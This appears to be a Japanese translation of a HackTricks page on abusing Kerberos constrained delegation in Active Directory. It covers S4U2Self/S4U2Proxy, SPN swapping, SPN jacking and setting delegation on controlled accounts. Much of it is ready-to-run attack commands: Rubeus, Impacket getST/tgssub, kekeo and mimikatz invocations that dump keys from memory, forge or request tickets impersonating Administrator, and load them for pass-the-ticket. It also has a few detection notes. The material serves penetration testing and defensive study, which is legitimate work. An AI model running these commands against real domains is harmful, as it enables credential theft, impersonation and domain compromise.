# <span class="translation-source-anchor" id="constrained-delegation"></span>制約付き委任

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="constrained-delegation-1"></span>制約付き委任

これを使用すると、ドメイン管理者は、コンピューターが任意のマシンの**サービス**に対して**ユーザーまたはコンピューターになりすます**ことを**許可**できます。

- **ユーザー自身へのサービス (_S4U2self_)：** 通常、**SPNを所有するサービスアカウント**は、任意のユーザーに代わって自身宛てのTGSを取得できます。そのアカウントの _userAccountControl_ に[TrustedToAuthForDelegation](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) (T2A4D) も設定されている場合、そのTGSは**転送可能**となり、これによってプロトコル遷移が**従来型の制約付き委任**で直接役立ちます。
- **ユーザーの代理としてサービスを利用 (_S4U2proxy_)：** **サービスアカウント**は、**msDS-AllowedToDelegateTo**に列挙されたSPN宛てに、ユーザーに代わってTGSを取得できます。S4U2Proxyで使用する証拠チケットは、委任先サービスに対する**転送可能な**チケットでなければなりません。これは、被害者から取得した実際のクライアント・サービス間チケット、または**S4U2Self + T2A4D**で生成したチケットのいずれかです。

**注意**：ADでユーザーに「_アカウントは機密であり、委任できない_」のマークが付いている場合、または**Protected Users**のメンバーである場合、通常、制約付き委任を通じてそのユーザーに**なりすますことはできません**。最新のドメインでは、委任が有効なアカウントを対象とする際、RC4のみを前提とせず、**AES**の素材を優先してください。

つまり、**サービスのハッシュを侵害**すると、**ユーザーになりすまし**て、そのユーザーに代わり、指定されたマシン上の任意の**サービス**への**アクセス**を取得できます（**権限昇格**の可能性あり）。

さらに、**ユーザーがなりすませるサービスだけでなく、あらゆるサービスにアクセスできます**。SPN（要求されたサービス名）は検証されないためです（チケット内のこの部分は暗号化も署名もされていません）。したがって、**CIFSサービス**にアクセスできる場合、たとえばRubeusの`/altservice`フラグを使って**HOSTサービス**にもアクセスできます。同じSPN差し替えの脆弱性は、**Impacket getST -altservice**などのツールでも悪用されます。

また、**DC上のLDAPサービスへのアクセス**は、**DCSync**を悪用するために必要です。

```bash:Enumerate
# Powerview
Get-DomainUser -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto
Get-DomainComputer -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto

#ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(msds-allowedtodelegateto=*))" --attributes cn,dnshostname,samaccountname,msds-allowedtodelegateto --json
```

```bash:Linux / LDAP enumeration
# NetExec: enumerate constrained / unconstrained / RBCD in one shot
nxc ldap dc.corp.local -u user -p 'Password123!' --find-delegation

# bloodyAD / msldap: LDAP-first enumeration from Linux
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap constrained
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap s4u2proxy
```

**オペレーター向けメモ：** **gMSA/sMSA**の確認では、**ADUC**やBloodHoundのスクリーンショットだけを信用しないでください。これらのアカウントでは通常の「委任」タブが表示されないことがよくあるため、生の **`userAccountControl`** 属性と **`msDS-AllowedToDelegateTo`** 属性を直接列挙してください。

```bash:Quick Way
# Generate TGT + TGS impersonating a user knowing the hash
Rubeus.exe s4u /user:sqlservice /domain:testlab.local /rc4:2b576acbe6bcfda7294d6bd18041b8fe /impersonateuser:administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:ldap /ptt
```

### <span class="translation-source-anchor" id="protocol-transition-vs-kerberos-only-constrained-delegation"></span>プロトコル遷移とKerberosのみの制約付き委任

侵害したアカウントに**T2A4D**が設定されていれば、通常、サービスキー/TGTだけで **`S4U2Self -> S4U2Proxy`** の一連の手順を完了できます。<sup>[[2]](#references)</sup>

**`msDS-AllowedToDelegateTo`** のみが設定されている場合（従来型の **「Kerberosのみを使用」** モード）、委任を悪用できる可能性はありますが、S4U2Proxyの証拠チケットは、委任先サービスに対する**転送可能なユーザー・サービス間チケット**でなければなりません。方法の1つは、**LSASS/ccache**から被害者のTGSを取得し、第2段階に渡すことです（Rubeusでは`/tgs:`を使用）。**転送不可能な** S4U2Selfチケットだけでは、従来型の制約付き委任には**不十分**です。それしか証拠チケットがない場合は、代わりに[リソースベースの制約付き委任](resource-based-constrained-delegation.md)を確認してください。<sup>[[2]](#references)</sup>

もう1つの条件付きの方法は、最初に委任先サービスへの[RBCD](resource-based-constrained-delegation.md)ホップを行うことです。目的のユーザーとサービスに対する**転送可能な**チケットが生成されれば、そのチケットを、後続のKerberosのみのS4U2Proxyホップの証拠として検証できます。最初のチケットのフラグ、委任先サービスのSPN、そのターゲット許可リスト、ユーザーに対する委任制限を確認してください。RBCD属性を制御できるだけでは、第2ホップが成立するとは限りません。

### <span class="translation-source-anchor" id="cross-domain-constrained-delegation-notes-2025"></span>ドメイン間の制約付き委任に関する注意事項（2025年以降）

**Windows Server 2012/2012 R2**以降、KDCはS4U2Proxy拡張を通じて**ドメイン／フォレストをまたぐ制約付き委任**をサポートしています。最新のビルド（Windows Server 2016～2025）でもこの動作は維持され、プロトコル遷移を示すPAC SIDが2つ追加されています。<sup>[[1]](#references)</sup>

- ユーザーが通常どおり認証された場合は、`S-1-18-1`（**AUTHENTICATION_AUTHORITY_ASSERTED_IDENTITY**）。
- サービスがプロトコル遷移を通じてIDをアサートした場合は、`S-1-18-2`（**SERVICE_ASSERTED_IDENTITY**）。

ドメイン間でプロトコル遷移を使用した場合、PAC内に`SERVICE_ASSERTED_IDENTITY`が含まれていることを確認してください。これはS4U2Proxyの処理が成功したことを示します。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="impacket--linux-tooling-altservice--full-s4u"></span>Impacket／Linuxツール（altserviceと完全なS4U）

最近のImpacket（0.11.x以降）では、Rubeusと同じS4UチェーンおよびSPNの入れ替えが利用できます。<sup>[[2]](#references)</sup>

```bash
# Get TGT for delegating service (hash/aes)
getTGT.py contoso.local/websvc$ -hashes :8c6264140d5ae7d03f7f2a53088a291d

# S4U2self + S4U2proxy in one go, impersonating Administrator to CIFS then swapping to HOST
getST.py -spn CIFS/dc.contoso.local -altservice HOST/dc.contoso.local \
         -impersonate Administrator contoso.local/websvc$ \
         -hashes :8c6264140d5ae7d03f7f2a53088a291d -k -dc-ip 10.10.10.5

# Inject resulting ccache
export KRB5CCNAME=Administrator.ccache
smbclient -k //dc.contoso.local/C$ -c 'dir'

# If you already have a ticket/ccache for the right host, rewrite only the service class offline
# (same SPN-swapping idea as Rubeus /altservice)
tgssub.py -in Administrator.ccache -out Administrator_HOST.ccache -altservice host/dc.contoso.local
export KRB5CCNAME=Administrator_HOST.ccache
```

ユーザーのSTを先に偽造する場合（例：オフラインのハッシュしかない場合）は、S4U2Proxyに**ticketer.py**と**getST.py**を組み合わせてください。動作するccacheがすでにあり、同じホストのサービスクラスだけを入れ替えたい場合は、`tgssub.py`も便利です。現在の既知の問題については、Impacketの未解決課題 #1713 を参照してください（偽造したSTがSPNキーと一致しない場合のKRB_AP_ERR_MODIFIED）。<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="spn-jacking-redirecting-a-constrained-delegation-target"></span>SPNジャッキング：制約付き委任の対象をリダイレクトする

従来の制約付き委任では、不変のターゲットSIDではなく、`msDS-AllowedToDelegateTo`内の**SPN文字列**が許可されます。S4U2Proxyの実行時に、KDCは現在そのSPNを所有しているアカウントを解決し、そのアカウントの長期キーでサービスチケットを暗号化します。そのため、委任元アカウントを制御し、別のサービス／コンピューターアカウントに対する`WriteSPN`権限があれば、`SeEnableDelegationPrivilege`がなくても、変更されていない委任制約の転送先を変更できます。<sup>[[5]](#references)[[6]](#references)</sup>

次の2つの方法があります。<sup>[[5]](#references)</sup>

- **ゴーストSPNジャッキング：** 以前の所有者が削除、名前変更された、またはSPNを削除されたため、許可済みSPNが孤立している場合です。そのSPNを目的のターゲットアカウントに直接追加します。
- **ライブSPNジャッキング：** SPNが引き続きソースアカウントに属している場合です。通常、SPNの重複検証によって宛先への書き込みは拒否されるため、両方のオブジェクトに`WriteSPN`が必要です。ソースからSPNを削除し、ターゲットに追加してチケットを取得した後、元の登録状態に戻します。

以下に示す抽象化されたLinuxでの手順では、許可されたSPNを移動し、侵害した委任元プリンシパルとしてS4Uを実行してから、チケットのサービス名を新しいターゲット上の有用なサービスに書き換えます。<sup>[[5]](#references)[[6]](#references)</sup>

```bash
# Omit this deletion for a ghost SPN
bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap delspn "$SOURCE_DN" "$DELEGATED_SPN"

bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap addspn "$TARGET_DN" "$DELEGATED_SPN"

getST.py -dc-ip "$DC_IP" -spn "$DELEGATED_SPN" \
  -impersonate Administrator -altservice "cifs/$TARGET_FQDN" \
  "$DOMAIN/$DELEGATING_ACCOUNT:$DELEGATING_PASSWORD"
```

`-altservice`は、別個の2つ目のプリミティブです。S4U2Proxyチケットは現在`$DELEGATED_SPN`を所有しているアカウント向けに暗号化されています。チケットのサービス名（`sname`）は暗号化されたチケット本文の外側にあるため、ツールを使って、同じアカウントキーを使用するサービスの別のサービスクラス／ホスト名に置き換えられます。SPNジャッキングでは、チケットを保護する**アカウントキー**を先に変更します。一方、サービスクラスの置き換えでは、そのチケットを**提示する場所**を変更します。<sup>[[5]](#references)[[6]](#references)</sup>

ライブジャッキングでは、正規のサービスに支障が出ないよう、チケットを取得した直後に2つのLDAP書き込みを元に戻してください。コンピューターアカウントの監査が有効なDCでは、あるコンピューターから`servicePrincipalName`が削除され、間を置かずに別のコンピューターに追加されているセキュリティイベント**4742**を探してください。特に、SPNのホスト名が宛先の`dNSHostName`と異なる場合に注目します。イベント**4769**と関連付けて確認します。S4U2Selfではクライアントとサービスに同じアカウントが指定され、S4U2Proxyでは**Transited Services**が設定されます。<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="configuring-delegation-on-a-controlled-account"></span>制御下にあるアカウントで委任を構成する

この方法には、コンピューターアカウントまたはサービスアカウントの委任属性に対する**実効書き込み権限**（たとえば`GenericAll`、または`WriteDACL`の後にACLを変更する権限）**と**、LDAPを変更するアカウントのユーザー権利`SeEnableDelegationPrivilege`が必要です。Microsoftでは、`msDS-AllowedToDelegateTo`を変更する際にこの権限が必要です。オブジェクト制御権限だけでは、この要件を回避できません。LDAPクライアント（**bloodyAD**など）を使ってプロトコル遷移の委任を設定する前に、両方の前提条件を確認してください。委任を設定します。<sup>[[Microsoft ADTS modify-operation security checks](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c714e48c-ea21-48b0-913d-fc065ab3dda3)]</sup>

```bash
# Set TRUSTED_TO_AUTH_FOR_DELEGATION and point delegation to CIFS/DC
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local add uac WEBSRV$ -f TRUSTED_TO_AUTH_FOR_DELEGATION
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local set object WEBSRV$ msDS-AllowedToDelegateTo -v 'cifs/dc.corp.local'
```

既存のコンピューターアカウントは、`ms-DS-MachineAccountQuota`が0の場合でも候補になり得ます。このクォータが制限するのは既定の方法による新しいコンピューターの作成であり、既存のオブジェクトに対する権限ではありません。設定済みの委任を利用するには、委任元アカウントのキーまたはパスワードを制御できること、有効なサービスプリンシパル名があること、そして資格情報を委任できる対象ユーザーがいることも必要です。これらの条件と、ディレクトリに対する実効アクセス権は、それぞれ個別に確認する必要があります。

- ステップ1: **許可されたサービスのTGTを取得する**

```bash:Get TGT
# The first step is to get a TGT of the service that can impersonate others
## If you are SYSTEM in the server, you might take it from memory
.\Rubeus.exe triage
.\Rubeus.exe dump /luid:0x3e4 /service:krbtgt /nowrap

# If you are SYSTEM, you might get the AES key or the RC4 hash from memory and request one
## Get AES/RC4 with mimikatz
mimikatz sekurlsa::ekeys

## Request with aes
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05 /opsec /nowrap

# Request with RC4
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /rc4:8c6264140d5ae7d03f7f2a53088a291d
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /rc4:cc098f204c5887eaa8253e7c2749156f /outfile:TGT_websvc.kirbi
```

> [!WARNING]
> コンピューター上でSYSTEM権限を取得しなくても、Printer Bugや非制約付き委任、NTLMリレー、Active Directory証明書サービスの悪用など、**他にもTGTチケット**や**RC4**、**AES256**を取得する方法があります。
>
> **TGTチケット（またはそのハッシュ）があれば、コンピューター全体を侵害せずにこの攻撃を実行できます。**

- ステップ2: **ユーザーになりすましてサービスのTGSを取得する**

```bash:Using Rubeus
# Obtain a TGS of the Administrator user to self
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /impersonateuser:Administrator /outfile:TGS_administrator

# Obtain service TGS impersonating Administrator (CIFS)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /outfile:TGS_administrator_CIFS

#Impersonate Administrator on different service (HOST)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:HOST /outfile:TGS_administrator_HOST

# Get S4U TGS + Service impersonated ticket in 1 cmd (instead of 2)
.\Rubeus.exe s4u /impersonateuser:Administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /user:dcorp-adminsrv$ /ticket:TGT_websvc.kirbi /nowrap

#Load ticket in memory
.\Rubeus.exe ptt /ticket:TGS_administrator_CIFS_HOST-dcorp-mssql.dollarcorp.moneycorp.local
```

```bash:kekeo + Mimikatz
#Obtain a TGT for the constrained-delegation user
tgt::ask /user:dcorp-adminsrv$ /domain:dollarcorp.moneycorp.local /rc4:8c6264140d5ae7d03f7f2a53088a291d

#Get a TGS for the service you are allowed (in this case time) and for other one (in this case LDAP)
tgs::s4u /tgt:TGT_dcorpadminsrv$@DOLLARCORP.MONEYCORP.LOCAL_krbtgt~dollarcorp.moneycorp.local@DOLLAR CORP.MONEYCORP.LOCAL.kirbi /user:Administrator@dollarcorp.moneycorp.local /service:time/dcorp-dc.dollarcorp.moneycorp.LOCAL|ldap/dcorpdc.dollarcorp.moneycorp.LOCAL

#Load the TGS in memory
Invoke-Mimikatz -Command '"kerberos::ptt TGS_Administrator@dollarcorp.moneycorp.local@DOLLARCORP.MONEYCORP.LOCAL_ldap~ dcorp-dc.dollarcorp.moneycorp.LOCAL@DOLLARCORP.MONEYCORP.LOCAL_ALT.kirbi"'
```

[**詳しくはired.teamをご覧ください。**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation) また、 [**https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61**](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Kerberosの制約付き委任の概要（Microsoft Learn、2025年）](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [2] [Impacketを使った委任の悪用（第2部）：制約付き委任（Black Hills、2025年）](https://www.blackhillsinfosec.com/abusing-delegation-with-impacket-part-2/)
- [3] [Kerberosの制約付き委任（ired.team）](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation)
- [4] [Kerberosity Killed the Domain: An Offensive Kerberos Overview（SpecterOps）](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [5] [Elad Shamir - SPNジャッキング：WriteSPNの悪用における例外的なケース](https://www.semperis.com/blog/spn-jacking-an-edge-case-in-writespn-abuse/)
- [6] [0xdf - HTB 海賊](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)

{{#include ../../banners/hacktricks-training.md}}
